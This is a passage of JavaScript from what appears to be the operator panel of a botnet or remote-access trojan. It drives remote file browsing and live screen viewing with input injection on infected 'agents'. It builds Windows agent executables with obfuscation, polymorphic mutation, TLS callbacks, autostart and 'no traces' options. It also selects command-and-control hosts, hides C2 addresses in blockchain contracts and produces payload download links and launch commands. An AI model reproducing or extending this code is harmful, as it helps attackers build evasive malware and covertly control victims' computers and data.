  let acc = '';
  segs.forEach((s) => {
    acc += '/' + s;
    items.push({ label: s, path: acc });
  });
  return items;
}

function renderBotFsCrumbs(path) {
  const el = document.getElementById('botFsCrumbs');
  if (!el) return;
  const items = botFsCrumbItems(path);
  el.innerHTML = items.map((it, i) => {
    const last = i === items.length - 1;
    const crumb = `<button type="button" class="bot-fs-crumb${last ? ' is-on' : ''}" data-path="${escAttr(it.path)}">${escHtml(it.label)}</button>`;
    return i ? `<span class="bot-fs-sep">/</span>${crumb}` : crumb;
  }).join('');
}

function renderBotFs(data) {
  const list = document.getElementById('botFsList');
  const pathEl = document.getElementById('botFsPath');
  if (!list) return;
  if (!data || !data.ok) {
    list.innerHTML = `<div class="bot-fs-idle">${escHtml(t('bots_fs_err'))}</div>`;
    return;
  }
  window._botFsPath = data.path || '';
  renderBotFsCrumbs(window._botFsPath);
  if (pathEl && document.activeElement !== pathEl) {
    pathEl.value = data.path === '*' ? '' : (data.path || '');
  }
  const rows = data.entries || [];
  if (!rows.length) {
    list.innerHTML = `<div class="bot-fs-idle">${escHtml(t('bots_fs_empty'))}</div>`;
    return;
  }
  const root = !window._botFsPath || window._botFsPath === '*';
  list.innerHTML = rows.map(e => {
    const dir = +e.d === 1;
    const name = String(e.n || '');
    const kind = botFsKind(window._botFsPath, name, dir);
    return `<div class="bot-fs-row" data-dir="${dir ? 1 : 0}" data-name="${escAttr(name)}" data-kind="${kind}">
      <span class="bot-fs-ico">${botFsIconSvg(kind)}</span>
      <span class="bot-fs-name">${escHtml(name)}</span>
      <span class="bot-fs-size">${dir || root ? '' : escHtml(formatFsSize(e.s))}</span>
    </div>`;
  }).join('');
}

function botFsSelect(el) {
  document.querySelectorAll('.bot-fs-row').forEach(r => r.classList.toggle('is-on', r === el));
}

function botFsOpen(el) {
  if (!el || +el.getAttribute('data-dir') !== 1) return;
  const name = el.getAttribute('data-name') || '';
  const next = joinBotFs(window._botFsPath || '', name);
  botFsGo(next);
}

function botFsMarkWait() {
  const list = document.getElementById('botFsList');
  if (list) list.innerHTML = `<div class="bot-fs-idle">${escHtml(t('bots_fs_wait'))}</div>`;
}

function botFsGo(path) {
  const p = String(path || '').trim();
  botFsMarkWait();
  sendBotCtl({ op: 'fs.list', path: p === '' ? '*' : p });
}

function botFsReload() {
  botFsGo(window._botFsPath || '*');
}

function botFsUp() {
  botFsGo(parentBotFs(window._botFsPath || ''));
}

function bindBotFsUi() {
  const list = document.getElementById('botFsList');
  const crumbs = document.getElementById('botFsCrumbs');
  if (list && !list.dataset.bound) {
    list.dataset.bound = '1';
    list.addEventListener('mousedown', (ev) => {
      if (ev.target.closest('.bot-fs-row')) ev.preventDefault();
    });
    list.addEventListener('click', (ev) => {
      const row = ev.target.closest('.bot-fs-row');
      if (!row) return;
      ev.preventDefault();
      botFsSelect(row);
      if (+row.getAttribute('data-dir') === 1) botFsOpen(row);
    });
    list.addEventListener('dblclick', (ev) => ev.preventDefault());
  }
  if (crumbs && !crumbs.dataset.bound) {
    crumbs.dataset.bound = '1';
    crumbs.addEventListener('click', (ev) => {
      const btn = ev.target.closest('.bot-fs-crumb');
      if (!btn) return;
      botFsGo(btn.getAttribute('data-path') || '*');
    });
  }
}

function renderBotRd(data) {
  if (!data || !data.ok || !data.img) return;
  const img = document.getElementById('botRdImg');
  const stage = document.getElementById('botRdStage');
  if (!img || !stage) return;
  window._botRdMeta = { w: +data.w || 0, h: +data.h || 0, sw: +data.sw || 0, sh: +data.sh || 0 };
  img.src = 'data:image/jpeg;base64,' + data.img;
  stage.classList.add('has-frame');
}

let _botRdTimer = null;
let _botRdPump = 0;
let _botRdBlobUrl = '';
let _botRdMoveAt = 0;

function botRdQuality() {
  const stage = document.getElementById('botRdStage');
  return (document.fullscreenElement === stage) ? 2 : 1;
}

async function botRdWatch(q) {
  const aid = window._botAgentId;
  if (!aid) return;
  const fd = new FormData();
  fd.append('action', 'bot_rd_watch');
  fd.append('agent', aid);
  fd.append('q', String(q));
  try {
    await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
  } catch (_) {}
}

function botRdSend(ev) {
  const aid = window._botAgentId;
  if (!aid || !window._botRdOn || !ev) return;
  if (document.getElementById('botRdViewOnly')?.checked) return;
  const fd = new FormData();
  fd.append('action', 'bot_rd_input');
  fd.append('agent', aid);
  fd.append('ev', ev);
  fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS }).catch(() => {});
}

function toggleBotRd() {
  if (window._botRdOn) stopBotRd();
  else startBotRd();
}

function startBotRd() {
  window._botRdOn = true;
  const btn = document.getElementById('botRdToggle');
  if (btn) btn.textContent = t('bots_rd_stop');
  const stage = document.getElementById('botRdStage');
  if (stage) stage.focus();
  botRdWatch(botRdQuality());
  if (_botRdTimer) clearInterval(_botRdTimer);
  _botRdTimer = setInterval(() => {
    if (window._botRdOn) botRdWatch(botRdQuality());
  }, 2500);
  const gen = ++_botRdPump;
  botRdPumpLoop(gen);
}

function stopBotRd(silent) {
  window._botRdOn = false;
  _botRdPump++;
  if (_botRdTimer) { clearInterval(_botRdTimer); _botRdTimer = null; }
  const btn = document.getElementById('botRdToggle');
  if (btn) btn.textContent = t('bots_rd_start');
  if (window._botAgentId) botRdWatch(0);
  const stage = document.getElementById('botRdStage');
  if (stage && document.fullscreenElement === stage) {
    document.exitFullscreen?.();
  }
}

async function botRdPumpLoop(gen) {
  const img = document.getElementById('botRdImg');
  const stage = document.getElementById('botRdStage');
  while (window._botRdOn && gen === _botRdPump && window._botAgentId) {
    try {
      const res = await fetch(`${STATS_API}?action=bot_rd_frame&agent=${encodeURIComponent(window._botAgentId)}&t=${Date.now()}`, FETCH_OPTS);
      if (res.status === 200) {
        const sw = parseInt(res.headers.get('X-Rd-SW') || '0', 10);
        const sh = parseInt(res.headers.get('X-Rd-SH') || '0', 10);
        const w = parseInt(res.headers.get('X-Rd-W') || '0', 10);
        const h = parseInt(res.headers.get('X-Rd-H') || '0', 10);
        if (sw && sh) window._botRdMeta = { w, h, sw, sh };
        const blob = await res.blob();
        const url = URL.createObjectURL(blob);
        const prev = _botRdBlobUrl;
        _botRdBlobUrl = url;
        if (img) img.src = url;
        if (stage) stage.classList.add('has-frame');
        if (prev) URL.revokeObjectURL(prev);
      }
    } catch (_) {}
    await new Promise(r => setTimeout(r, 40));
  }
}

function toggleBotRdFs() {
  const stage = document.getElementById('botRdStage');
  if (!stage) return;
  if (!window._botRdOn) startBotRd();
  if (document.fullscreenElement === stage) document.exitFullscreen?.();
  else stage.requestFullscreen?.();
}

function mapBotRdClick(ev) {
  const img = document.getElementById('botRdImg');
  const meta = window._botRdMeta;
  if (!img || !meta || !img.naturalWidth) return null;
  const r = img.getBoundingClientRect();
  const scale = Math.min(r.width / img.naturalWidth, r.height / img.naturalHeight);
  const dw = img.naturalWidth * scale;
  const dh = img.naturalHeight * scale;
  const ox = r.left + (r.width - dw) / 2;
  const oy = r.top + (r.height - dh) / 2;
  const ix = (ev.clientX - ox) / scale;
  const iy = (ev.clientY - oy) / scale;
  if (ix < 0 || iy < 0 || ix > img.naturalWidth || iy > img.naturalHeight) return null;
  const sw = meta.sw || img.naturalWidth;
  const sh = meta.sh || img.naturalHeight;
  return {
    x: Math.round(ix / img.naturalWidth * sw),
    y: Math.round(iy / img.naturalHeight * sh),
  };
}

function botRdKeyVk(ev) {
  const map = {
    Backspace: 8, Tab: 9, Enter: 13, Shift: 16, Control: 17, Alt: 18, Pause: 19,
    CapsLock: 20, Escape: 27, Space: 32, PageUp: 33, PageDown: 34, End: 35, Home: 36,
    ArrowLeft: 37, ArrowUp: 38, ArrowRight: 39, ArrowDown: 40, Insert: 45, Delete: 46,
    Meta: 91, ContextMenu: 93,
  };
  if (map[ev.key] != null) return map[ev.key];
  if (ev.key && ev.key.length === 1) {
    const c = ev.key.toUpperCase().charCodeAt(0);
    if (c >= 65 && c <= 90) return c;
    if (c >= 48 && c <= 57) return c;
  }
  if (ev.key && /^F([1-9]|1[0-2])$/.test(ev.key)) return 111 + parseInt(ev.key.slice(1), 10);
  return ev.keyCode || 0;
}

async function toggleBotPool(enabled, inputEl) {
  const pool = window._botPool;
  if (!pool?.token) {
    if (inputEl) inputEl.checked = !enabled;
    return;
  }
  if (inputEl) inputEl.disabled = true;
  const fd = new FormData();
  fd.append('action', 'bot_toggle');
  fd.append('token', pool.token);
  fd.append('enabled', enabled ? '1' : '0');
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) {
      if (inputEl) inputEl.checked = !enabled;
      alert(data.error || t('error'));
      return;
    }
    pool.enabled = enabled ? 1 : 0;
    const lab = document.getElementById('botPoolPowerLabel');
    if (lab) lab.textContent = enabled ? t('bots_on') : t('bots_off');
  } catch (e) {
    if (inputEl) inputEl.checked = !enabled;
    alert(t('error') + ': ' + (e.message || 'network'));
  } finally {
    if (inputEl) inputEl.disabled = false;
  }
}

function copyBotLaunch(btn) {
  const el = document.getElementById('botLaunchCmd');
  const v = (el?.textContent || '').trim();
  if (!v || v === '—') return;
  copyText(v);
  if (btn) {
    btn.textContent = t('copied');
    btn.classList.add('copied');
    setTimeout(() => { btn.textContent = t('copy'); btn.classList.remove('copied'); }, 1600);
  }
}

async function refreshBotCmd(btn) {
  const pool = window._botPool;
  if (!pool?.token) return;
  const fd = new FormData();
  fd.append('action', 'bot_refresh_cmd');
  fd.append('token', pool.token);
  if (btn) btn.disabled = true;
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (!data.ok) { alert(data.error || t('error')); return; }
    const el = document.getElementById('botLaunchCmd');
    if (el) el.textContent = data.launch_command || '';
    if (pool) pool.launch_command = data.launch_command || '';
    if (btn) flashBtn(btn);
  } catch (e) {
    alert(t('error') + ': ' + (e.message || 'network'));
  } finally {
    if (btn) btn.disabled = false;
  }
}

const BOT_MORPH_KEYS = ['obfuscate', 'mutation', 'tls_callbacks', 'runtime_morph', 'autostart', 'no_traces', 'custom_entry'];
const BOT_MORPH_LEVELS = ['obf_level', 'morph_level'];
const BOT_MORPH_PRESETS = {
  rec: { obfuscate: 1, mutation: 1, tls_callbacks: 0, runtime_morph: 1, autostart: 0, no_traces: 1, custom_entry: 1, obf_level: 2, morph_level: 2 },
  full: { obfuscate: 1, mutation: 1, tls_callbacks: 1, runtime_morph: 1, autostart: 1, no_traces: 1, custom_entry: 1, obf_level: 3, morph_level: 3 },
  min: { obfuscate: 1, mutation: 0, tls_callbacks: 0, runtime_morph: 0, autostart: 0, no_traces: 1, custom_entry: 0, obf_level: 1, morph_level: 1 },
};

function botChainOn() {
  return !!document.getElementById('botChainOn')?.classList.contains('is-on');
}

function botChainAddr(id) {
  const v = String(document.getElementById(id)?.value || '').trim().toLowerCase();
  return /^0x[a-f0-9]{40}$/.test(v) ? v : '';
}

function botChainFromUi() {
  return {
    on: botChainOn() ? 1 : 0,
    contract: String(document.getElementById('botChainContract')?.value || '').trim(),
    inner: String(document.getElementById('botChainInner')?.value || '').trim(),
  };
}

function seedBotChainFromPlugins() {
  const cEl = document.getElementById('botChainContract');
  const iEl = document.getElementById('botChainInner');
  if (cEl && !String(cEl.value || '').trim()) {
    cEl.value = document.getElementById('pluginChainContract')?.value || '';
  }
  if (iEl && !String(iEl.value || '').trim()) {
    iEl.value = document.getElementById('pluginChainInner')?.value || '';
  }
  const hEl = document.getElementById('botChainHost');
  if (hEl && !String(hEl.value || '').trim()) {
    const plug = document.getElementById('pluginChainHost')?.value || '';
    const tag = document.getElementById('botBuildTag')?.value || '';
    hEl.value = plug || (typeof botBuildHostFor === 'function' ? botBuildHostFor(tag) : '') || (typeof botC2Hosts === 'function' ? (botC2Hosts()[0] || '') : '');
  }
  refreshBotChainBlob();
  probeBotChain();
}

function botChainHostValue() {
  const el = document.getElementById('botChainHost');
  let host = String(el?.value || '').trim();
  if (host) return host.replace(/^https?:\/\//i, '').replace(/\/.*$/, '');
  const tag = document.getElementById('botBuildTag')?.value || '';
  host = (typeof botBuildHostFor === 'function' ? botBuildHostFor(tag) : '') || (typeof botC2Hosts === 'function' ? (botC2Hosts()[0] || '') : '');
  host = String(host || '').trim().replace(/^https?:\/\//i, '').replace(/\/.*$/, '');
  if (el && host && !el.value) el.value = host;
  return host;
}

function onBotChainHostInput() {
  const host = botChainHostValue();
  if (host && typeof setBotBuildHost === 'function') {
    setBotBuildHost(document.getElementById('botBuildTag')?.value || '', host);
  }
  const box = document.getElementById('botMorphOpts');
  if (box) box.dataset.dirty = '1';
  refreshBotChainBlob();
}

let _botChainProbeT = 0;
let _botChainProbe = { live: 0, has_label: 0, addr: '' };

function probeBotChain() {
  const addr = botChainAddr('botChainContract');
  const el = document.getElementById('botChainProbe');
  _botChainProbe = { live: 0, has_label: 0, addr };
  if (!el) return;
  if (!addr) { el.textContent = ''; return; }
  el.textContent = '…';
  clearTimeout(_botChainProbeT);
  _botChainProbeT = setTimeout(async () => {
    try {
      const fd = new FormData();
      fd.append('action', 'bot_chain_probe');
      fd.append('contract', addr);
      const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
      const data = await readResJson(res);
      if (botChainAddr('botChainContract') !== addr) return;
      _botChainProbe = { live: data.live ? 1 : 0, has_label: data.has_label ? 1 : 0, addr };
      if (!data.live) el.textContent = t('bots_chain_probe_dead');
      else if (!data.has_label) el.textContent = t('bots_chain_probe_noset');
      else el.textContent = t('bots_chain_probe_ok');
    } catch (_) {
      if (el) el.textContent = '';
    }
  }, 400);
}

function refreshBotChainBlob() {
  const on = botChainOn();
  const box = document.getElementById('botChainBox');
  if (box) box.hidden = !on;
  const hostEl = document.getElementById('botChainHost');
  const host = botChainHostValue();
  if (hostEl && host && !String(hostEl.value || '').trim()) hostEl.value = host;
  const first = botChainAddr('botChainContract');
  const inner = botChainAddr('botChainInner');
  const el1 = document.getElementById('botChainBlob');
  const el2 = document.getElementById('botChainBlob2');
  let blob1 = '';
  let blob2 = '';
  if (first && typeof chainSealText === 'function') {
    blob1 = inner ? chainSealText(inner, first, '') : (typeof chainSealHost === 'function' ? chainSealHost(host, first, '') : '');
    blob2 = inner && typeof chainSealHost === 'function' ? chainSealHost(host, inner, blob1) : '';
  }
  if (el1) el1.value = blob1;
  if (el2) el2.value = blob2;
  const sol = document.getElementById('botChainSol');
  if (sol && typeof STATS_API === 'string' && STATS_API) {
    sol.href = STATS_API + (STATS_API.includes('?') ? '&' : '?') + 'action=bot_chain_sol';
  }
}

function botMorphFromUi() {
  const out = {};
  BOT_MORPH_KEYS.forEach((k) => {
    out[k] = document.querySelector('#botMorphOpts [data-morph="' + k + '"]')?.classList.contains('is-on') ? 1 : 0;
  });
  BOT_MORPH_LEVELS.forEach((k) => {
    const el = document.querySelector('#botMorphOpts [data-morph-level="' + k + '"]');
    const n = parseInt(el?.value || '2', 10);
    out[k] = n < 1 ? 1 : n > 3 ? 3 : n;
  });
  return out;
}

function botMorphLevelInput(el) {
  const box = document.getElementById('botMorphOpts');
  if (box) box.dataset.dirty = '1';
  const key = el?.dataset?.morphLevel;
  const out = document.querySelector('#botMorphOpts [data-level-out="' + key + '"]');
  if (out) out.textContent = String(el.value || '2');
  botMorphSyncSummary();
}

function botMorphSyncSummary() {
  const m = botMorphFromUi();
  const n = BOT_MORPH_KEYS.filter((k) => m[k]).length;
  const sum = document.getElementById('botMorphSummary');
  if (sum) {
    sum.textContent = n
      ? (n + ' · ' + t('bots_morph_obf_lvl') + ' ' + m.obf_level + ' · ' + t('bots_morph_pe_lvl') + ' ' + m.morph_level)
      : t('bots_morph_none');
  }
  document.querySelectorAll('#botMorphPop [data-preset]').forEach((btn) => {
    const p = BOT_MORPH_PRESETS[btn.dataset.preset] || {};
    const same = BOT_MORPH_KEYS.every((k) => (p[k] ? 1 : 0) === (m[k] ? 1 : 0))
      && BOT_MORPH_LEVELS.every((k) => (p[k] || 2) === m[k]);
    btn.classList.toggle('is-on', same);
  });
}

function applyBotMorphUi(morph, fromServer) {
  const box = document.getElementById('botMorphOpts');
  const pop = document.getElementById('botMorphPop');
  if (fromServer && (box?.dataset.dirty === '1' || (pop && !pop.hidden))) {
    return;
  }
  const m = morph || {};
  BOT_MORPH_KEYS.forEach((key) => {
    const el = document.querySelector('#botMorphOpts [data-morph="' + key + '"]');
    if (!el) return;
    if (m[key] !== undefined) {
      el.classList.toggle('is-on', !!+m[key]);
    }
  });
  BOT_MORPH_LEVELS.forEach((key) => {
    const el = document.querySelector('#botMorphOpts [data-morph-level="' + key + '"]');
    if (!el) return;
    if (m[key] !== undefined) {
      el.value = String(m[key] < 1 ? 1 : m[key] > 3 ? 3 : m[key]);
      const out = document.querySelector('#botMorphOpts [data-level-out="' + key + '"]');
      if (out) out.textContent = el.value;
    }
  });
  botMorphSyncSummary();
}

function toggleBotMorphRow(btn) {
  if (!btn || document.getElementById('botAgentBar')?.classList.contains('is-locked')) return;
  btn.classList.toggle('is-on');
  const box = document.getElementById('botMorphOpts');
  if (box) box.dataset.dirty = '1';
  botMorphSyncSummary();
  refreshBotChainBlob();
}

function applyBotMorphPreset(name) {
  const box = document.getElementById('botMorphOpts');
  if (box) box.dataset.dirty = '1';
  applyBotMorphUi(BOT_MORPH_PRESETS[name] || BOT_MORPH_PRESETS.rec);
}

function closeBotMorphPop() {
  const box = document.getElementById('botMorphOpts');
  const pop = document.getElementById('botMorphPop');
  if (pop) pop.hidden = true;
  if (box) box.classList.remove('is-open');
}

function closeBotBuildPops() {
  if (!window._botShareOpen && !window._botMenuOpen) return;
  window._botShareOpen = '';
  window._botMenuOpen = '';
  document.querySelectorAll('.bot-build-slot.is-menu, .bot-build-slot.is-share').forEach((el) => {
    el.classList.remove('is-menu', 'is-share');
  });
  const list = document.getElementById('botBuildsList');
  if (list?.dataset.sig) {
    const parts = list.dataset.sig.split('|');
    if (parts.length >= 4) {
      parts[2] = '';
      parts[3] = '';
      list.dataset.sig = parts.join('|');
    }
  }
}

function toggleBotMorphMenu(ev) {
  ev?.stopPropagation?.();
  const box = document.getElementById('botMorphOpts');
  const pop = document.getElementById('botMorphPop');
  if (!box || !pop) return;
  const open = pop.hidden;
  closeBotBuildPops();
  pop.hidden = !open;
  box.classList.toggle('is-open', open);
  if (open) {
    seedBotChainFromPlugins();
    botMorphSyncSummary();
  }
}

document.addEventListener('pointerdown', (e) => {
  const box = document.getElementById('botMorphOpts');
  const pop = document.getElementById('botMorphPop');
  if (box && pop && !pop.hidden && !box.contains(e.target)) {
    closeBotMorphPop();
  }
  const hold = e.target.closest('.bot-build-gear-wrap, .bot-build-share, .bot-build-menu');
  if ((window._botShareOpen || window._botMenuOpen) && !hold) {
    closeBotBuildPops();
  }
}, true);
if (document.getElementById('botMorphOpts')) botMorphSyncSummary();

function botBuildStepLabel(evt) {
  const step = String(evt?.step || '');
  const file = String(evt?.file || '').trim();
  if (step === 'morph') return t('bots_agent_step_morph');
  if (step === 'compile' && file) return t('bots_agent_step_compile', { file });
  if (step === 'link') return t('bots_agent_step_link', { file: file || 'cfmd_agent.exe' });
  if (step === 'configure') return t('bots_agent_step_configure');
  if (step === 'prepare') return t('bots_agent_step_prepare');
  if (step === 'copy') return t('bots_agent_step_copy');
  return String(evt?.line || t('bots_agent_building'));
}

async function readBotBuildNdjson(res, onEvt) {
  const ctype = (res.headers.get('content-type') || '').toLowerCase();
  const isNd = ctype.includes('ndjson') || ctype.includes('text/plain');
  if (!res.body || !res.body.getReader || (!isNd && ctype.includes('application/json'))) {
    const data = await readResJson(res);
    onEvt(data && data.t ? data : { t: 'done', ...(data || { ok: 0 }) });
    return;
  }
  const reader = res.body.getReader();
  const dec = new TextDecoder();
  let buf = '';
  for (;;) {
    const chunk = await reader.read();
    buf += dec.decode(chunk.value || new Uint8Array(), { stream: !chunk.done });
    const parts = buf.split('\n');
    buf = parts.pop() || '';
    for (const raw of parts) {
      const line = raw.trim();
      if (!line) continue;
      try { onEvt(JSON.parse(line)); } catch (_) {}
    }
    if (chunk.done) break;
  }
  const tail = buf.trim();
  if (tail) {
    try { onEvt(JSON.parse(tail)); } catch (_) {}
  }
}

function resetBotBuildUi(keepErr) {
  const bar = document.getElementById('botAgentBar');
  const track = document.getElementById('botBuildTrack');
  const fill = document.getElementById('botBuildFill');
  const lineEl = document.getElementById('botBuildLine');
  if (bar && !keepErr) bar.classList.remove('is-err', 'is-done', 'is-building');
  if (track) track.hidden = true;
  if (fill) fill.style.width = '0%';
  if (lineEl) { lineEl.hidden = true; lineEl.textContent = ''; }
}

let _botBuildPollTimer = null;

function botBuildErrorText(data) {
  const err = data?.error || '';
  if (err === 'windows_only') return t('bots_agent_err_windows');
  if (err === 'no_toolchain') return t('bots_agent_err_toolchain');
  if (err === 'no_bridge') return t('bots_agent_err_bridge');
  if (err === 'morph_failed') return t('bots_agent_err_morph');
  if (err === 'build_server_busy') return t('build_err_busy');
  if (err === 'worker_dead') return t('bots_agent_err_worker');
  if (err === 'register') return t('bots_agent_err_register');
  if (err === 'no_contract') return t('bots_agent_err_no_contract');
  if (err === 'bad_contract') return t('bots_agent_err_bad_contract');
  if (err === 'bad_inner') return t('bots_agent_err_bad_inner');
  if (err === 'dead_contract') return t('bots_agent_err_dead_contract');
  return err || t('bots_agent_err_build');
}

function applyBotBuildProgress(data) {
  if (!data) return;
  const pct = Math.max(4, Math.min(99, parseInt(data.pct, 10) || 0));
  const line = botBuildStepLabel(data) || data.line || t('bots_agent_building');
  if (window._botPendingBuild) {
    window._botPendingBuild.pct = pct;
    window._botPendingBuild.line = line;
    if (data.tag) window._botPendingBuild.tag = data.tag;
  }
  const slot = document.querySelector('.bot-build-slot.is-pending');
  if (slot) slot.style.setProperty('--build-pct', String(pct));
  const meta = document.getElementById('botPendingMeta');
  if (meta) meta.textContent = line;
  const lineEl = document.getElementById('botBuildLine');
  if (lineEl && data.line && data.step !== 'prepare' && data.step !== 'queued') {
    lineEl.textContent = data.line;
  }
}

function finishBotBuildUi(data) {
  const pool = window._botPool;
  const btn = document.getElementById('botAgentBuildBtn');
  const label = btn?.querySelector('.bot-build-btn-label') || btn;
  const bar = document.getElementById('botAgentBar');
  const statusEl = document.getElementById('botAgentStatus');
  const lineEl = document.getElementById('botBuildLine');
  const fill = document.getElementById('botBuildFill');
  stopBotBuildPoll();
  const ok = !!data && +data.ok === 1;
  if (!ok) {
    if (bar) {
      bar.classList.remove('is-building');
      bar.classList.add('is-err');
    }
    if (statusEl) statusEl.textContent = botBuildErrorText(data);
    if (lineEl) {
      const hint = String(data?.detail || '').trim();
      const logLines = String(data?.log || lineEl.textContent || '').split('\n').map(s => s.trim()).filter(Boolean);
      const fromLog = [...logLines].reverse().find(l => /error:|undefined reference|No such file|No rule to make|fatal/i.test(l) && !/^make: \*\*\*/.test(l));
      const last = hint || fromLog || logLines.filter(l => !/^make: \*\*\*/.test(l)).pop() || '';
      lineEl.textContent = last.startsWith('http') ? '' : last;
      lineEl.hidden = !lineEl.textContent;
    }
  } else {
    if (fill) fill.style.width = '100%';
    if (data.launch_command && pool) {
      pool.launch_command = data.launch_command;
      const cmdEl = document.getElementById('botLaunchCmd');
      if (cmdEl) cmdEl.textContent = data.launch_command;
    }
    if (data.agent && pool) pool.agent = data.agent;
    if (bar) {
      bar.classList.remove('is-building');
      bar.classList.add('is-done');
    }
    const morphBox = document.getElementById('botMorphOpts');
    if (morphBox) morphBox.dataset.dirty = '';
    resetBotBuildUi(false);
  }
  if (btn) {
    btn.dataset.busy = '0';
    btn.disabled = false;
  }
  if (label) label.textContent = t('bots_agent_build');
  window._botPendingBuild = null;
  renderBotAgent(window._botPool, window._botsCanUse);
  startBotsPoll();
  loadBots(true);
}

function stopBotBuildPoll() {
  if (_botBuildPollTimer) {
    clearInterval(_botBuildPollTimer);
    _botBuildPollTimer = null;
  }
}

function startBotBuildPoll() {
  if (_botBuildPollTimer) return;
  _botBuildPollTimer = setInterval(() => { pollBotBuildStatus(); }, 600);
}

async function pollBotBuildStatus() {
  const pool = window._botPool;
  if (!pool?.token) return;
  try {
    const res = await fetch(`${STATS_API}?action=bot_build_status&token=${encodeURIComponent(pool.token)}`, FETCH_OPTS);
    const data = await readResJson(res);
    if (data.running) {
      applyBotBuildProgress(data);
      return;
    }
    if (data.done) {
      finishBotBuildUi(data);
      return;
    }
    if (window._botPendingBuild) {
      const started = window._botPendingBuild.startedAt || Date.now();
      window._botPendingBuild.startedAt = started;
      if (Date.now() - started > 180000) {
        finishBotBuildUi({ ok: 0, error: 'worker_dead' });
      }
    }
  } catch (_) {}
}

async function buildBotAgent(btn) {
  const pool = window._botPool;
  if (!pool?.token) return;
  const msg = document.getElementById('botAgentMsg');
  const statusEl = document.getElementById('botAgentStatus');
  const bar = document.getElementById('botAgentBar');
  const label = btn?.querySelector('.bot-build-btn-label') || btn;
  if (msg) { msg.textContent = ''; msg.hidden = true; msg.className = 'bot-dex-msg'; }
  const tagEl = document.getElementById('botBuildTag');
  const tag = String(tagEl?.value || pool.agent?.tag || '').trim() || 'build1';
  window._botPendingBuild = { tag, line: t('bots_agent_building'), pct: 4, startedAt: Date.now() };
  renderBotBuilds(pool, window._botsCanUse);
  requestAnimationFrame(() => {
    const slot = document.querySelector('.bot-build-slot.is-pending');
    if (slot) slot.style.setProperty('--build-pct', '4');
  });
  if (bar) {
    bar.classList.remove('is-done', 'is-err');
    bar.classList.add('is-building');
  }
  if (statusEl) statusEl.textContent = '';
  if (btn) {
    btn.disabled = true;
    btn.dataset.busy = '1';
  }
  if (label) label.textContent = t('bots_agent_building');
  const fd = new FormData();
  fd.append('action', 'bot_build_agent');
  fd.append('token', pool.token);
  fd.append('tag', tag);
  const host = botBuildHostFor(tag);
  if (host) fd.append('host', host);
  if (tagEl) tagEl.dataset.dirty = '';
  const morph = botMorphFromUi();
  Object.entries(morph).forEach(([k, v]) => {
    fd.append('morph_' + k, BOT_MORPH_LEVELS.includes(k) ? String(v) : (v ? '1' : '0'));
  });
  const chain = botChainFromUi();
  if (chain.on && !/^0x[a-f0-9]{40}$/i.test(chain.contract)) {
    finishBotBuildUi({ ok: 0, error: 'no_contract' });
    return;
  }
  if (chain.on && _botChainProbe.addr === botChainAddr('botChainContract') && !_botChainProbe.live) {
    finishBotBuildUi({ ok: 0, error: 'dead_contract' });
    return;
  }
  fd.append('chain_on', String(chain.on));
  fd.append('chain_contract', chain.contract);
  fd.append('chain_inner', chain.inner);
  try {
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await readResJson(res);
    if (!data.ok) {
      finishBotBuildUi(data);
      return;
    }
    startBotBuildPoll();
    startBotsPoll();
    pollBotBuildStatus();
  } catch (e) {
    finishBotBuildUi({ ok: 0, error: 'build_failed' });
  }
}

function downloadBotAgent(tag) {
  const pool = window._botPool;
  if (!pool?.token) return;
  const q = tag ? `&tag=${encodeURIComponent(tag)}` : '';
  window.location.href = `${STATS_API}?action=bot_agent_download&token=${encodeURIComponent(pool.token)}${q}`;
}

function botAgentShareOrigin() {
  const host = String(_payloadHost || '').trim();
  if (host) return originForHost(host);
  if (typeof SITE_ORIGIN === 'string' && SITE_ORIGIN) return SITE_ORIGIN.replace(/\/$/, '');
  return location.origin;
}

function botShareUrl(share) {
  const path = String(share?.url_path || '');
  return path ? `${botAgentShareOrigin()}/${path.replace(/^\//, '')}` : '';
}

function botC2Hosts() {
  const d = window._botDiscovery || {};
  const out = [];
  const add = (h) => {
    h = String(h || '').trim();
    if (!h) return;
    const low = h.toLowerCase();
    if (out.some((x) => x.toLowerCase() === low)) return;
    out.push(h);
  };
  (d.c2_hosts || []).forEach(add);
  add(d.bridge_host);
  (d.discovery_proxy_ips || []).forEach(add);
  [].concat(d.sync_urls || [], d.bridge_urls || []).forEach((u) => {
    try { add(new URL(u).hostname); } catch (_) {}
  });
  return out;
}

function botHostPickHtml(hosts, selected, tag) {
  const cur = String(selected || hosts[0] || '').toLowerCase();
  const tagAttr = escAttr(tag || '');
  return hosts.map((h) => {
    const on = h.toLowerCase() === cur ? ' is-on' : '';
    return `<button type="button" class="bot-host-pick${on}" data-host="${escAttr(h)}" data-tag="${tagAttr}" onclick="pickBotBuildHost(this)">${escHtml(h)}</button>`;
  }).join('');
}

function fillBotHostSelect(sel, selected) {
  sel = sel || document.getElementById('botBuildHost');
  const row = document.getElementById('botBuildHostRow');
  const list = document.getElementById('botBuildHostList');
  const hosts = botC2Hosts();
  const cur = String(selected || sel?.value || window._botBuildHostDefault || hosts[0] || '');
  const picked = hosts.find((h) => h.toLowerCase() === cur.toLowerCase()) || hosts[0] || '';
  if (row) row.hidden = !hosts.length;
  if (sel) sel.value = picked;
  window._botBuildHostDefault = picked;
  if (list) list.innerHTML = hosts.length ? botHostPickHtml(hosts, picked, '') : '';
  const chainHost = document.getElementById('botChainHost');
  if (chainHost && picked) chainHost.value = picked;
}

function pickBotBuildHost(btn) {
  const host = String(btn?.dataset?.host || '');
  const tag = String(btn?.dataset?.tag || '');
  if (!host) return;
  setBotBuildHost(tag, host);
  fillBotHostSelect(document.getElementById('botBuildHost'), host);
  const chainHost = document.getElementById('botChainHost');
  if (chainHost) chainHost.value = host;
  refreshBotChainBlob();
  const root = btn.closest('.bot-host-picks');
  root?.querySelectorAll('.bot-host-pick').forEach((el) => {
    el.classList.toggle('is-on', String(el.dataset.host || '').toLowerCase() === host.toLowerCase());
  });
}

function setBotBuildHost(tag, host) {
  host = String(host || '');
  window._botBuildHost = window._botBuildHost || {};
  if (tag) window._botBuildHost[tag] = host;
  window._botBuildHostDefault = host;
}

function botBuildHostFor(tag) {
  const map = window._botBuildHost || {};
  if (tag && map[tag]) return map[tag];
  if (tag) {
